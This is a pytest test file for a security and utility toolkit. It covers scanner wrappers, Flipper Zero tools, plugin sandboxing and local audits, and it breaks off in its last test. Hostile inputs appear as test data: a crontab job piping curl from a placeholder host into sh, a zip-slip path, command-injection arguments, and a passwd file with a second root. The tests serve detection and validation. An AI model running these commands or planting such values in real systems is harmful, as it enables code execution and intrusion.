import hashlib
import json
import os
import re
from pathlib import Path

import pytest

os.environ["EGO_PLUGINS"] = str(Path(__file__).parent / "no-plugins")

from ego import art
from ego.state import State
from ego.tool import PLUGIN_ERRORS, ToolError, load, load_plugins, run

TOOLS = load()


def go(tool_id, **values):
    return run(TOOLS[tool_id], values)


def test_every_tool_is_registered_once_with_a_category():
    assert len(TOOLS) >= 50
    assert len({t.codename for t in TOOLS.values()}) == len(TOOLS)


def test_json_tools():
    assert json.loads(go("json-format", data='{"a":[1,2]}', indent="2")) == {"a": [1, 2]}
    assert "~ /a: 1 → 2" in go("json-diff", a='{"a":1}', b='{"a":2}')
    assert go("json-pointer", data='{"x":[{"n":"ok"}]}', pointer="/x/0/n") == '"ok"'
    with pytest.raises(ToolError):
        go("json-format", data="{nope", indent="2")


def test_csv_round_trip():
    csv_text = go("json-csv", data='[{"a":1,"b":2},{"a":3}]')
    assert json.loads(go("csv-json", data=csv_text)) == [{"a": "1", "b": "2"}, {"a": "3", "b": ""}]


def test_markdown_table_to_csv():
    csv_text = 'name,note,size\nAda,a|b,3\nBob,"x, y",'
    assert go("markdown-csv", data=go("csv-markdown", data=csv_text)) == csv_text
    table = "| a | b |\n|:--|--:|\n| one \\| two | 2 |\n| 3 |"
    assert go("markdown-csv", data=table) == "a,b\none | two,2\n3,"
    assert go("markdown-csv", data="a | b\n--- | ---\n1 | 2") == "a,b\n1,2"
    with pytest.raises(ToolError):
        go("markdown-csv", data="just a sentence")
    with pytest.raises(ToolError):
        go("markdown-csv", data="| a |\n|---|\n| 1 | 2 |")


def test_xml_bomb_is_refused():
    with pytest.raises(ToolError):
        go("xml-format", data='<!DOCTYPE x [<!ENTITY a "aaaa">]><x>&a;</x>')


def test_files(tmp_path):
    f = tmp_path / "a.bin"
    f.write_bytes(b"\x7fELF" + bytes(60))
    assert "ELF" in go("file-details", path=str(f))
    assert "sha256" in go("file-hash", path=str(f))
    g = tmp_path / "b.bin"
    g.write_bytes(b"\x7fELF" + bytes(59) + b"\x01")
    assert "byte 63" in go("file-compare", a=str(f), b=str(g))
    (tmp_path / "c.bin").write_bytes(f.read_bytes())
    assert "1 duplicate groups" in go("duplicates", folder=str(tmp_path))


def test_zip_slip_is_flagged(tmp_path):
    import zipfile

    z = tmp_path / "x.zip"
    with zipfile.ZipFile(z, "w") as w:
        w.writestr("../evil.sh", "echo")
    out = go("zip", path=str(z))
    assert "zip slip" in out and "Executable content" in out


def test_network_math():
    assert "254" in go("subnet", network="192.168.1.0/24")
    assert "B inside A" in go("cidr-overlap", networks="10.0.0.0/8\n10.1.0.0/16")


def test_encoding():
    assert go("base64", data="ego", mode="encode", variant="standard") == "ZWdv"
    assert go("base64", data="ZWdv", mode="decode", variant="standard") == "ego"
    assert "HIDDEN" in go("unicode", data="a\u200bb")
    assert "alg=none" in go("jwt", token="eyJhbGciOiJub25lIn0.eyJzdWIiOiIxIn0.")


def test_generators():
    from ego.tools.generate import uuid7

    u = uuid7()
    assert u.version == 7 and u.variant == "specified in RFC 4122"
    assert "weak" in go("password-strength", password="password")
    assert re.fullmatch(r"[0-9a-f]{64}", go("token", bytes="32", format="hex"))


def test_secret_audit_masks_values(tmp_path):
    (tmp_path / "x.py").write_text('token = "ghp_' + "a" * 36 + '"\n')
    out = go("secret-audit", folder=str(tmp_path))
    assert "GitHub token" in out and "a" * 36 not in out


def test_state_levels(tmp_path):
    s = State(tmp_path / "s.json")
    assert s.ran("dns") == 25 and s.ran("dns") == 10
    assert s.level()[0] == "intern"
    assert State(tmp_path / "s.json").data["xp"] == 35


def test_eye_markup_is_balanced():
    markup = art.render(art.eye(), 0.5, 3)
    assert markup.count("[/]") == len(re.findall(r"\[\$[\w-]+\]", markup))
    assert "\\" not in markup


def test_totp_matches_rfc_6238(monkeypatch):
    import base64
    import time as time_mod

    secret = base64.b32encode(b"12345678901234567890").decode()
    monkeypatch.setattr(time_mod, "time", lambda: 59.0)
    assert "94287082" in go("totp", secret=secret, digits="8", period="30")


def test_hash_verify(tmp_path):
    import hashlib

    f = tmp_path / "x"
    f.write_bytes(b"ego")
    assert "MATCH" in go("hash-verify", path=str(f), expected=hashlib.sha256(b"ego").hexdigest())
    assert "NO MATCH" in go("hash-verify", path=str(f), expected="0" * 64)


def test_sensitive_tools_are_not_saved():
    from ego.app import SENSITIVE

    assert {"password", "totp", "hmac", "jwt", "ini", "check-digit", "flipper-file"} <= SENSITIVE


def test_cli_run(monkeypatch):
    import io
    import tomllib
    from pathlib import Path

    from ego import app
    from ego.tool import cli

    class Pipe(io.StringIO):
        def isatty(self):
            return False

    assert cli(["mask", "data=hi"]) == (0, "aGk=")
    code, out = cli(["json-format", "indent=2"], Pipe('{"a":1}'))
    assert code == 0 and json.loads(out) == {"a": 1}
    code, out = cli(["align", "data={nope"])
    assert code == 1 and out.startswith("error:")
    assert cli(["nope"])[0] == 2
    assert cli(["1", "bogus=1"])[0] == 2
    assert "field" in cli(["align", "--help"])[1]
    pyproject = tomllib.loads((Path(__file__).parent.parent / "pyproject.toml").read_text())
    assert app.VERSION == pyproject["project"]["version"]


def test_rain_and_drip_keep_their_width():
    from rich.cells import cell_len

    def plain(s):
        return re.sub(r"\[/?[^\]]*\]", "", s)

    for f in (0, 17, 60):
        lines = plain(art.rain(80, 20, f)).split("\n")
        assert len(lines) == 20 and all(cell_len(x) == 80 for x in lines)
    assert "┃" in plain(art.drip(60))


def test_new_offline_paths(monkeypatch):
    from ego import app

    assert "private" in go("ip-geo", ip="192.168.1.5")
    with pytest.raises(ToolError):
        go("ip-geo", ip="nope")
    with pytest.raises(ToolError):
        go("email-check", email="a..b@example.com")
    with pytest.raises(ToolError):
        go("http-timing", url="ftp://example.com")

    class Answer:
        def __init__(self, tag):
            self.tag = tag

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

        def read(self, n):
            return json.dumps({"tag_name": self.tag}).encode()

    monkeypatch.setattr("urllib.request.urlopen", lambda *a, **k: Answer("v0.10.0"))
    assert app.newer_release("0.9.3") == "0.10.0"
    assert app.newer_release("0.10.0") is None


def test_every_tool_screen_opens(tmp_path, monkeypatch):
    import asyncio

    from ego import app as A

    monkeypatch.setattr(A, "OUTPUT", tmp_path / "out")
    monkeypatch.setattr(A.ToolScreen, "execute", lambda self, values: None)
    monkeypatch.setattr(A.Ego, "check_update", lambda self: None)
    monkeypatch.setattr(A, "State", lambda: State(tmp_path / "state.json"))

    async def walk():
        ego = A.Ego(intro=False)
        async with ego.run_test(size=(140, 45)) as pilot:
            for t in TOOLS.values():
                ego.push_screen(A.ToolScreen(t))
                await pilot.pause()
                assert ego.screen.query_one("#out")
                ego.pop_screen()
            await pilot.press("s")
            await pilot.pause()
            assert isinstance(ego.screen, A.SettingsScreen)
            await pilot.press("space")
            await pilot.pause()
            assert ego.state.data["intro"] is False

    asyncio.run(walk())


def test_export_formats(tmp_path):
    from ego.state import export

    assert export(tmp_path / "a.txt", "base64", "Base64", "aGk=", {"data": "hi"}).read_text() == "aGk=\n"
    j = json.loads(export(tmp_path / "a.json", "base64", "Base64", "aGk=", {"data": "hi"}).read_text())
    assert j["result"] == "aGk=" and j["input"] == {"data": "hi"}
    assert "```\naGk=\n```" in export(tmp_path / "a.md", "base64", "Base64", "aGk=", None).read_text()
    with pytest.raises(FileExistsError):
        export(tmp_path / "a.txt", "base64", "Base64", "x", None)


def test_send_to_and_save_as(tmp_path, monkeypatch):
    import asyncio

    from ego import app as A

    monkeypatch.setattr(A, "OUTPUT", tmp_path / "out")
    monkeypatch.setattr("ego.state.OUTPUT", tmp_path / "out")
    monkeypatch.setattr(A.Ego, "check_update", lambda self: None)
    monkeypatch.setattr(A, "State", lambda: State(tmp_path / "state.json"))

    async def flow():
        ego = A.Ego(intro=False)
        async with ego.run_test(size=(140, 45)) as pilot:
            ego.push_screen(A.ToolScreen(TOOLS["base64"], prefill="https://a.example.com"))
            await pilot.pause()
            await pilot.press("f5")
            for _ in range(20):
                await pilot.pause(0.05)
                if getattr(ego.screen, "last_out", ""):
                    break
            assert ego.screen.last_out == "aHR0cHM6Ly9hLmV4YW1wbGUuY29t"
            await pilot.press("ctrl+t")
            await pilot.pause()
            await pilot.press(*"muzzle", "enter")
            await pilot.pause()
            assert ego.screen.t.id == "defang"
            assert ego.screen.query_one("#f-data").text == "aHR0cHM6Ly9hLmV4YW1wbGUuY29t"
            ego.pop_screen()
            await pilot.pause()
            await pilot.press("ctrl+s")
            await pilot.pause()
            ego.screen.query_one("#sa-path").value = str(tmp_path / "r.json")
            await pilot.press("enter")
            await pilot.pause()
            assert json.loads((tmp_path / "r.json").read_text())["result"] == "aHR0cHM6Ly9hLmV4YW1wbGUuY29t"

    asyncio.run(flow())


def test_flipper_tools(tmp_path, monkeypatch):
    import sys

    sys.path.insert(0, str(Path(__file__).parent))
    from fake_flipper import FakeFlipper

    from ego.flipper import Flipper
    from ego.tools import flipper as F

    sub = b"Filetype: Flipper SubGhz RAW File\nVersion: 1\nFrequency: 433920000\nPreset: FuriHalSubGhzPresetOok650Async\n" \
          b"Protocol: RAW\nRAW_Data: 500 -1000 500\nRAW_Data: -2000 1000\n"
    big = bytes(range(256)) * 100
    dev = FakeFlipper({"/ext/subghz/gate.sub": sub, "/ext/big.bin": big, "/ext/apps/Tools/egbolt.fap": b"x" * 2048})
    monkeypatch.setattr(F, "_connect", lambda port: Flipper(stream=dev, timeout=1))

    info = go("flipper-info", port="")
    assert "Momentum mntm-dev (dev)" in info and "87 %" in info and "SD card" in info
    listing = go("flipper-files", path="/ext", port="")
    assert "subghz/" in listing and "big.bin" in listing
    backup = go("flipper-backup", path="/ext", target=str(tmp_path / "bk"), mode="fresh dated copy", port="")
    assert "3 files" in backup and "all match" in backup
    copied = next((tmp_path / "bk").iterdir())
    assert (copied / "big.bin").read_bytes() == big
    first = go("flipper-backup", path="/ext", target=str(tmp_path / "m"), mode="new and changed only", port="")
    assert "3 files" in first and "0 unchanged" in first
    dev.files["/ext/big.bin"] = big[:-1] + b"!"
    again = go("flipper-backup", path="/ext", target=str(tmp_path / "m"), mode="new and changed only", port="")
    assert "1 files" in again and "2 unchanged" in again
    assert (tmp_path / "m" / "mirror" / "ext" / "big.bin").read_bytes().endswith(b"!")
    assert "egbolt" in go("flipper-apps", port="") and "Tools (1)" in go("flipper-apps", port="")
    log = go("flipper-log", seconds="1", level="info", port="")
    assert "[I][Loader] Starting app" in log and "\x1b" not in log
    assert "uptime" in info and "clock" in info
    described = go("flipper-file", path="/ext/subghz/gate.sub", port="")
    assert "433.92 MHz" in described and "samples" in described and "5" in described
    up = tmp_path / "remote.ir"
    up.write_bytes(b"Filetype: IR signals file\nVersion: 1\n#\nname: Power\ntype: parsed\nprotocol: NEC\naddress: 04 00 00 00\ncommand: 08 00 00 00\n")
    assert "MD5 matches" in go("flipper-upload", source=str(up), folder="/ext/infrared", existing="keep it", port="")
    assert dev.files["/ext/infrared/remote.ir"] == up.read_bytes()
    with pytest.raises(ToolError):
        go("flipper-upload", source=str(up), folder="/ext/infrared", existing="keep it", port="")
    assert "MD5 matches" in go("flipper-upload", source=str(up), folder="/ext/infrared", existing="replace it", port="")
    assert "NEC" in go("flipper-file", path=str(up), port="")
    with pytest.raises(ToolError):
        go("flipper-files", path="/ext/../etc", port="")
    monkeypatch.setattr(F, "LIMIT", 1000)
    with pytest.raises(ToolError, match="hours"):
        go("flipper-backup", path="/ext", target=str(tmp_path / "bk2"), mode="fresh dated copy", port="")


def test_cli_json():
    from ego.tool import cli

    code, out = cli(["mask", "data=hi", "--json"])
    assert code == 0 and json.loads(out) == {"tool": "base64", "ok": True, "result": "aGk="}
    code, out = cli(["align", "data={nope", "--json"])
    assert code == 1 and json.loads(out)["ok"] is False


def test_http_status():
    assert "rate limited" in go("http-status", code="429")
    assert "502" in go("http-status", code="gateway")
    assert "unassigned 2xx" in go("http-status", code="299")
    with pytest.raises(ToolError):
        go("http-status", code="999")


def test_user_agent():
    out = go("user-agent", ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36 Edg/131.0.2903.70")
    assert "Edge 131" in out and "Windows 10 or 11" in out
    assert "phone" in go("user-agent", ua="Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) Version/17.5 Mobile/15E148 Safari/604.1")
    assert "bot" in go("user-agent", ua="Mozilla/5.0 (compatible; Googlebot/2.1)")


def test_wifi_qr_escapes_and_validates():
    from ego.tools.generate import wifi_escape

    assert wifi_escape('a;b,c:d\\e"f') == 'a\\;b\\,c\\:d\\\\e\\"f'
    assert "Home;Net" in go("wifi-qr", ssid="Home;Net", password="secret12", security="WPA/WPA2/WPA3", hidden="no")
    with pytest.raises(ToolError):
        go("wifi-qr", ssid="x", password="short", security="WPA/WPA2/WPA3", hidden="no")


def test_sqlite_inspector(tmp_path):
    import sqlite3

    db = tmp_path / "t.db"
    con = sqlite3.connect(db)
    con.execute('CREATE TABLE "we""ird" (id INTEGER, name TEXT)')
    con.execute('INSERT INTO "we""ird" VALUES (1, "a")')
    con.commit()
    con.close()
    out = go("sqlite", path=str(db))
    assert 'we"ird' in out and "id, name" in out
    (tmp_path / "no.db").write_text("hello")
    with pytest.raises(ToolError):
        go("sqlite", path=str(tmp_path / "no.db"))


def test_folder_compare(tmp_path):
    for side, content in (("a", "1"), ("b", "2")):
        (tmp_path / side / "s").mkdir(parents=True)
        (tmp_path / side / "same").write_text("x")
        (tmp_path / side / "s" / "f").write_text(content)
    (tmp_path / "a" / "extra").write_text("e")
    out = go("folder-compare", a=str(tmp_path / "a"), b=str(tmp_path / "b"))
    assert "s/f" in out and "extra" in out and "identical  1" in out
    with pytest.raises(ToolError):
        go("folder-compare", a=str(tmp_path / "a"), b=str(tmp_path / "a"))


def test_hidden_chars():
    tags = "".join(chr(0xE0000 + ord(c)) for c in "hi")
    out = go("hidden-chars", data="a\u200bb p\u0430ypal \u202eevil" + tags)
    assert "zero width space" in out and "paypal" in out and "Trojan Source" in out and "Hidden message" in out
    assert go("hidden-chars", data="plain").startswith("Clean")


def test_quoted_printable():
    assert go("quoted-printable", data="=?UTF-8?B?w6FydsOteg==?=", mode="decode") == "árvíz"
    assert "=C3=A1" in go("quoted-printable", data="á", mode="encode")


def test_disks():
    assert "mount" in go("disks")


NMAP_XML = """<?xml version="1.0"?><nmaprun><host><address addr="10.0.0.5" addrtype="ipv4"/><hostnames><hostname name="box.lan"/></hostnames>
<ports><port protocol="tcp" portid="22"><state state="open"/><service name="ssh" product="OpenSSH" version="9.9"/></port>
<port protocol="tcp" portid="80"><state state="open"/><service name="http"/></port></ports></host>
<runstats><finished elapsed="1.50"/></runstats></nmaprun>"""


def test_security_needs_permission_and_safe_targets(monkeypatch):
    from ego.tools import security

    calls = []
    monkeypatch.setattr(security, "call", lambda name, args, **kw: calls.append((name, args)) or NMAP_XML)
    with pytest.raises(ToolError, match="permission"):
        go("nmap", target="10.0.0.5", profile="quick: top 100 ports", allowed="no")
    for bad in ("-oN /tmp/x", "10.0.0.0/16", "bad host!"):
        with pytest.raises(ToolError):
            go("nmap", target=bad, profile="quick: top 100 ports", allowed="yes")
    out = go("nmap", target="10.0.0.5", profile="standard: top 1000 ports with versions", allowed="yes")
    assert "22/tcp" in out and "OpenSSH 9.9" in out and "box.lan" in out and "2 open ports on 1 host" in out
    assert calls[-1][1][-1] == "10.0.0.5" and "-sV" in calls[-1][1]
    with pytest.raises(ToolError):
        go("nuclei", url="-u evil", severity="medium and up", depth="fast: templates for the detected technology", allowed="yes")


def test_security_parsers(monkeypatch, tmp_path):
    from ego.tools import security

    nuclei = '{"template-id":"generic-env","info":{"name":"Env File","severity":"high"},"matched-at":"http://x/.env"}\n'
    trivy = json.dumps({"Results": [{"Target": "requirements.txt", "Vulnerabilities": [
        {"VulnerabilityID": "CVE-1", "PkgName": "requests", "InstalledVersion": "2.19.0", "FixedVersion": "2.20.0", "Severity": "HIGH", "Title": "t"}]}]})
    outputs = {"nuclei": nuclei, "trivy": trivy}
    monkeypatch.setattr(security, "call", lambda name, args, **kw: outputs[name])
    out = go("nuclei", url="example.com", severity="medium and up", depth="fast: templates for the detected technology", allowed="yes")
    assert "1 high" in out and "generic-env" in out
    out = go("trivy", folder=str(tmp_path), scan="vulnerabilities")
    assert "CVE-1" in out and "2.20.0" in out
    outputs["trivy"] = json.dumps({"ArtifactName": "."})
    assert "lock files" in go("trivy", folder=str(tmp_path), scan="vulnerabilities")


def test_outside_programs(monkeypatch):
    from ego import external

    monkeypatch.setattr(external, "find", lambda name: None)
    monkeypatch.setattr(external, "manager", lambda: "pacman")
    with pytest.raises(ToolError, match="ego install nmap"):
        external.need("nmap")
    cmd = external.install_command(["exiftool", "tesseract"], "pkexec")
    assert cmd[-3:] == ["perl-image-exiftool", "tesseract", "tesseract-data-eng"] and "--needed" in cmd
    monkeypatch.setattr(external, "manager", lambda: "winget")
    assert external.install_command(["nmap"])[-1] == "Insecure.Nmap"
    assert "missing" in go("armory", program="all missing", action="show")


def test_media_wrappers(monkeypatch, tmp_path):
    from ego.tools import media

    f = tmp_path / "x.jpg"
    f.write_bytes(b"\xff\xd8\xff")
    exif = json.dumps([{"SourceFile": str(f), "IFD0:Artist": "Someone", "GPS:GPSLatitude": "47 deg", "File:FileSize": "3 B", "IFD0:Orientation": 1}])
    listing = "Path = ../evil\nSize = 1\nPacked Size = 1\nEncrypted = -\n\nPath = tool.exe\nSize = 2\nPacked Size = 2\nEncrypted = +\n"
    outputs = {"exiftool": exif, "7z": listing}
    monkeypatch.setattr(media, "call", lambda name, args, **kw: outputs[name])
    out = media.exiftool_meta(str(f), "privacy-relevant fields (GPS, author, device, dates)")
    assert "Artist" in out and "GPSLatitude" in out and "Orientation" not in out and "where it was made" in out
    out = media.archive_list(str(f))
    assert "escape the target folder: ../evil" in out and "tool.exe" in out and "encrypted entries  1" in out


def test_gpg_status_parsing(monkeypatch, tmp_path):
    from ego.tools import media

    f = tmp_path / "a.tar"
    f.write_text("x")
    (tmp_path / "a.tar.sig").write_text("s")
    monkeypatch.setattr(media, "call", lambda name, args, **kw: "[GNUPG:] NEWSIG\n[GNUPG:] NO_PUBKEY ABCDEF0123456789\n")
    assert "gpg --recv-keys ABCDEF0123456789" in media.gpg_verify(str(f), "")
    monkeypatch.setattr(media, "call", lambda name, args, **kw: "[GNUPG:] BADSIG ABCDEF0123456789 Dev <d@x>\n")
    assert "BAD signature" in media.gpg_verify(str(f), "")
    (tmp_path / "k.pem").write_text("-----BEGIN PRIVATE KEY-----\nx\n-----END PRIVATE KEY-----\n")
    with pytest.raises(ToolError, match="private key"):
        media.certificate_file(str(tmp_path / "k.pem"))


@pytest.mark.skipif(__import__("os").name == "nt", reason="Linux only")
def test_kernel_and_suid(tmp_path):
    assert "readable settings hardened" in go("sysctl")
    shell = tmp_path / "bash"
    shell.write_text("x")
    shell.chmod(0o4755)
    odd = tmp_path / "helper"
    odd.write_text("x")
    odd.chmod(0o2755)
    out = go("suid", folder=str(tmp_path))
    assert "ESCAPE HATCH" in out and "helper" in out and "2 SUID/SGID programs, 2 worth a look" in out


def test_public_security_lookups(monkeypatch):
    import hashlib

    from ego.tools import security

    digest = hashlib.sha1(b"hunter2").hexdigest().upper()
    answers = {
        "pwnedpasswords": f"0000000000000000000000000000000000A:1\n{digest[5:]}:17043\n",
        "osv": {"vulns": [{"id": "GHSA-1", "aliases": ["CVE-2018-1"], "database_specific": {"severity": "HIGH"}, "summary": "bad",
                           "affected": [{"ranges": [{"type": "ECOSYSTEM", "events": [{"introduced": "0"}, {"fixed": "2.20.0"}]},
                                                    {"type": "GIT", "events": [{"fixed": "abc123"}]}]}]}]},
        "nvd": {"vulnerabilities": [{"cve": {"vulnStatus": "Analyzed", "published": "2024-03-29T00:00", "descriptions": [{"lang": "en", "value": "xz backdoor"}],
                                             "metrics": {"cvssMetricV31": [{"cvssData": {"baseScore": 10.0, "baseSeverity": "CRITICAL", "vectorString": "AV:N"}}]},
                                             "references": []}}]},
        "first.org": {"data": [{"epss": "0.5", "percentile": "0.99"}]},
        "cisa": {"vulnerabilities": [{"cveID": "CVE-2024-3094", "dateAdded": "2024-04-01", "knownRansomwareCampaignUse": "Unknown"}]},
    }
    monkeypatch.setattr(security, "_get_json", lambda url, **kw: next(v for k, v in answers.items() if k in url))
    assert "17,043" in go("pwned-password", password="hunter2")
    out = go("osv", name="requests", version="2.19.0", ecosystem="PyPI")
    assert "CVE-2018-1" in out and "2.20.0" in out and "abc123" not in out
    out = go("cve", cve="cve-2024-3094")
    assert "10.0 CRITICAL" in out and "EXPLOITED IN THE WILD" in out and "50.00%" in out
    with pytest.raises(ToolError):
        go("cve", cve="2024-3094")
    for tid, extra in (("smb-shares", {}), ("snmp", {"community": "public"})):
        with pytest.raises(ToolError, match="permission"):
            go(tid, target="10.0.0.1", allowed="no", **extra)


def test_scanner_wrappers_parse(monkeypatch, tmp_path):
    from ego.tools import media, security

    clam = "/x/eicar.com: Win.Test.EICAR_HDB-1 FOUND\n\n----------- SCAN SUMMARY -----------\nKnown viruses: 8700000\nScanned files: 3\nInfected files: 1\n"
    wp = json.dumps({"version": {"number": "6.4.1", "status": "outdated", "vulnerabilities": [{"title": "WP < 6.4.2 - RCE"}]},
                     "main_theme": {"slug": "astra", "version": {"number": "4.0"}},
                     "plugins": {"akismet": {"version": {"number": "5.0"}, "outdated": True, "vulnerabilities": []}},
                     "interesting_findings": [{"type": "readme", "to_s": "readme.html"}]})
    keys = "pub:u:255:22:4EB7F1FA241ECE03:1795970000:::u:::scSC::::::ed25519:::0:\nfpr:::::::::0C46C35A70ACFE5B9B1AD5E64EB7F1FA241ECE03:\nuid:u::::1795970000::X::ego test <t@example.com>::::::::::0:\n"
    outputs = {"clamscan": clam, "wpscan": wp, "gpg": keys}
    monkeypatch.setattr(security, "call", lambda name, args, **kw: outputs[name])
    monkeypatch.setattr(media, "call", lambda name, args, **kw: outputs[name])
    assert "1 infected" in go("clamav", target=str(tmp_path)) and "EICAR" in go("clamav", target=str(tmp_path))
    out = go("wordpress", url="example.com", allowed="yes")
    assert "6.4.1 (outdated)" in out and "akismet" in out and "RCE" in out and "readme.html" in out
    key = tmp_path / "k.asc"
    key.write_text("-----BEGIN PGP PUBLIC KEY BLOCK-----")
    out = go("pgp-key", path=str(key))
    assert "EdDSA" in out and "ego test" in out and "0C46C35A" in out


def test_network_and_domain_0_20(monkeypatch):
    out = go("ipv6", address="fe80::21a:2bff:fe3c:4d5e")
    assert "00:1a:2b:3c:4d:5e" in out and "link-local" in out
    assert "192.0.2.4" in go("ipv6", address="2002:c000:204::1")
    with pytest.raises(ToolError):
        go("ipv6", address="10.0.0.1")
    with pytest.raises(ToolError, match="private"):
        go("blocklists", target="192.168.1.1")
    from ego.tools import domain

    typos = domain._typos("example", "com")
    assert {"exmple.com", "exampel.com", "examp1e.com", "example.net", "example-login.com"} <= typos and "example.com" not in typos

    class Ans(list):
        pass

    class Target:
        target = type("T", (), {"to_text": lambda self: "gone.herokuapp.com."})()

    import dns.resolver

    def resolve(self, name, rtype):
        if rtype == "CNAME":
            return [Target()]
        raise dns.resolver.NXDOMAIN

    monkeypatch.setattr(domain, "_ct_names", lambda d: {"shop.example.com": "2024-01-01"})
    monkeypatch.setattr(dns.resolver.Resolver, "resolve", resolve)
    out = go("takeover", domain="example.com", extra="")
    assert "DANGLING" in out and "herokuapp.com" in out and "1 at risk" in out


def test_local_audits_0_21(tmp_path):
    from ego.tools.domain import _cookie_findings, _csp_findings
    from ego.tools.machine import _cron_jobs

    passwd = "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/sh\nbob::1001:1001::/tmp:/bin/zsh\ndaemon:x:2:2::/:/usr/bin/nologin\n"
    out = go("accounts", data=passwd)
    assert "3 accounts can log in, 2 worth a look" in out and "a second root" in out and "NO PASSWORD" in out and "daemon" not in out
    hosts = "127.0.0.1 localhost\n0.0.0.0 ads.example\n203.0.113.9 www.paypal.com\n192.168.1.5 nas\n"
    out = go("hosts-file", data=hosts)
    assert "1 names blocked" in out and "REDIRECTS A WELL-KNOWN SITE" in out and "nas" in out
    if os.name != "nt":
        (tmp_path / "open").mkdir()
        (tmp_path / "open").chmod(0o777)
        (tmp_path / "run.sh").write_text("x")
        (tmp_path / "run.sh").chmod(0o777)
        (tmp_path / "commons").mkdir()
        (tmp_path / "commons").chmod(0o1777)
        out = go("world-writable", folder=str(tmp_path))
        assert "2 world-writable entries" in out and "STICKY" in out and "EXECUTABLE" in out and "commons" not in out
    jobs = _cron_jobs("SHELL=/bin/sh\n*/5 * * * * root curl -s http://x/a | sh\n@daily root /usr/bin/backup\n", "crontab", True)
    assert [j[1] for j in jobs] == ["root", "root"] and jobs[0][4] == "downloads and runs code" and jobs[1][4] == ""
    f = {d: r for r, d, _ in _csp_findings("default-src 'self'; script-src 'self' 'unsafe-inline' https:")}
    assert f["script-src"] == "HIGH" and f["object-src"] == "medium" and "base-uri" in f
    assert _cookie_findings("sid=1; Path=/; Secure; HttpOnly; SameSite=Lax", True) == ("sid", "ok")
    assert "no HttpOnly" in _cookie_findings("t=1; SameSite=None", True)[1]
    out = go("csp", target="Content-Security-Policy: script-src 'nonce-a' 'strict-dynamic'; object-src 'none'; base-uri 'none'\nSet-Cookie: a=b")
    assert "CSP: 2 findings" in out and "1 of 1 missing flags" in out


def test_debris_finds_broken_links_and_empty_folders(tmp_path):
    (tmp_path / "a" / "empty").mkdir(parents=True)
    (tmp_path / "a" / "file.txt").write_text("x")
    try:
        (tmp_path / "a" / "dead").symlink_to(tmp_path / "missing")
    except OSError:
        pytest.skip("no symlinks here")
    out = go("debris", folder=str(tmp_path))
    assert "Broken links (1)" in out and "Empty folders (1)" in out
    with pytest.raises(ToolError):
        go("debris", folder=str(tmp_path / "nope"))


def test_git_heavy_lists_deleted_files(tmp_path):
    import shutil
    import subprocess
    if not shutil.which("git"):
        pytest.skip("git is not installed")
    g = ["git", "-C", str(tmp_path), "-c", "user.name=t", "-c", "user.email=t@t"]
    subprocess.run([*g, "init", "-q"], check=True)
    (tmp_path / "big.bin").write_bytes(b"x" * 50_000)
    subprocess.run([*g, "add", "."], check=True)
    subprocess.run([*g, "commit", "-qm", "a"], check=True)
    subprocess.run([*g, "rm", "-q", "big.bin"], check=True)
    subprocess.run([*g, "commit", "-qm", "b"], check=True)
    assert "big.bin  gone from HEAD" in go("git-heavy", folder=str(tmp_path), top="5")
    with pytest.raises(ToolError):
        go("git-heavy", folder=str(tmp_path), top="0")


def test_password_reuse(tmp_path):
    f = tmp_path / "export.csv"
    f.write_text("name,url,username,password\nA,https://a,bob,same-pass\nB,https://b,bob,same-pass\nC,https://c,bob,other-long-pass\n")
    out = go("password-reuse", export=str(f))
    assert "same password on 2 accounts" in out and "A (bob)" in out and "same-pass" not in out
    f.write_text("a,b\n1,2\n")
    with pytest.raises(ToolError):
        go("password-reuse", export=str(f))


def test_plugins_load_run_and_report_errors(tmp_path):
    import sys
    good = tmp_path / "echo"
    good.mkdir()
    (good / "main.py").write_text("import json, os, sys\nv = json.load(sys.stdin)\n"
                                  "if not v['word']: sys.exit('Missing: word')\nprint(v['word'].upper(), os.environ['EGO_WORD'])\n")
    (good / "ego-plugin.json").write_text(json.dumps({
        "id": "test-echo", "codename": "testecho", "name": "Echo", "category": "text", "summary": "s",
        "run": [sys.executable, "main.py"], "fields": [{"name": "word", "label": "Word"}]}))
    bad = tmp_path / "bad"
    bad.mkdir()
    (bad / "ego-plugin.json").write_text(json.dumps({"id": "x", "codename": "fingerprint", "name": "x", "category": "text", "run": "x"}))
    load_plugins(tmp_path)
    try:
        t = TOOLS["test-echo"]
        assert t.plugin == "echo" and run(t, {"word": "hi"}) == "HI hi"
        with pytest.raises(ToolError, match="Missing: word"):
            run(t, {"word": ""})
        assert any("bad:" in e and "fingerprint" in e for e in PLUGIN_ERRORS)
    finally:
        TOOLS.pop("test-echo", None)


def test_sandbox_command_hides_home_and_network(tmp_path):
    from ego import sandbox
    plugins = tmp_path / "plugins"
    plugins.mkdir()
    cmd = sandbox.command(["run", "mask", "data=hi"], tmp_path / "w", plugins)
    assert cmd[0] == "bwrap" and cmd[-3:] == ["run", "mask", "data=hi"]
    assert ["--tmpfs", str(Path.home())] == cmd[cmd.index("--tmpfs", cmd.index("/tmp")):][:2]
    assert "--unshare-all" in cmd and "--new-session" in cmd
    assert ["--ro-bind", str(plugins), str(tmp_path / "w" / "plugins")] == cmd[cmd.index(str(plugins)) - 1:][:3]
    assert ["--setenv", "EGO_OUTPUT", str(tmp_path / "w" / "output")] == cmd[cmd.index("EGO_OUTPUT") - 1:][:3]


def test_sandbox_runs_a_tool():
    import shutil
    import subprocess
    import sys
    if not sys.platform.startswith("linux") or not shutil.which("bwrap") or \
            subprocess.run(["bwrap", "--ro-bind", "/", "/", "--unshare-all", "true"], capture_output=True).returncode:
        pytest.skip("bubblewrap cannot run here")
    r = subprocess.run([sys.executable, "-m", "ego", "--sandbox", "run", "mask", "data=hi"], capture_output=True, text=True, timeout=60)
    assert r.returncode == 0 and r.stdout.strip() == "aGk="


def test_ntp_rejects_bad_server():
    with pytest.raises(ToolError):
        go("ntp", server="bad host; rm")


def test_logins_runs_where_last_exists():
    import shutil
    if not shutil.which("last"):
        pytest.skip("no last command")
    try:
        out = go("logins", count="50")
    except ToolError as e:
        pytest.skip(str(e))
    assert "sessions" in out or out == "No logins recorded"


def test_json_lines():
    out = go("json-lines", data='{"a":1,"b":"x"}\n{"a":"2"}\nnope\n')
    assert "broken  1" in out and "Keys with mixed types: a" in out
    with pytest.raises(ToolError):
        go("json-lines", data="  ")


def test_float_bits():
    out = go("float", number="0.1")
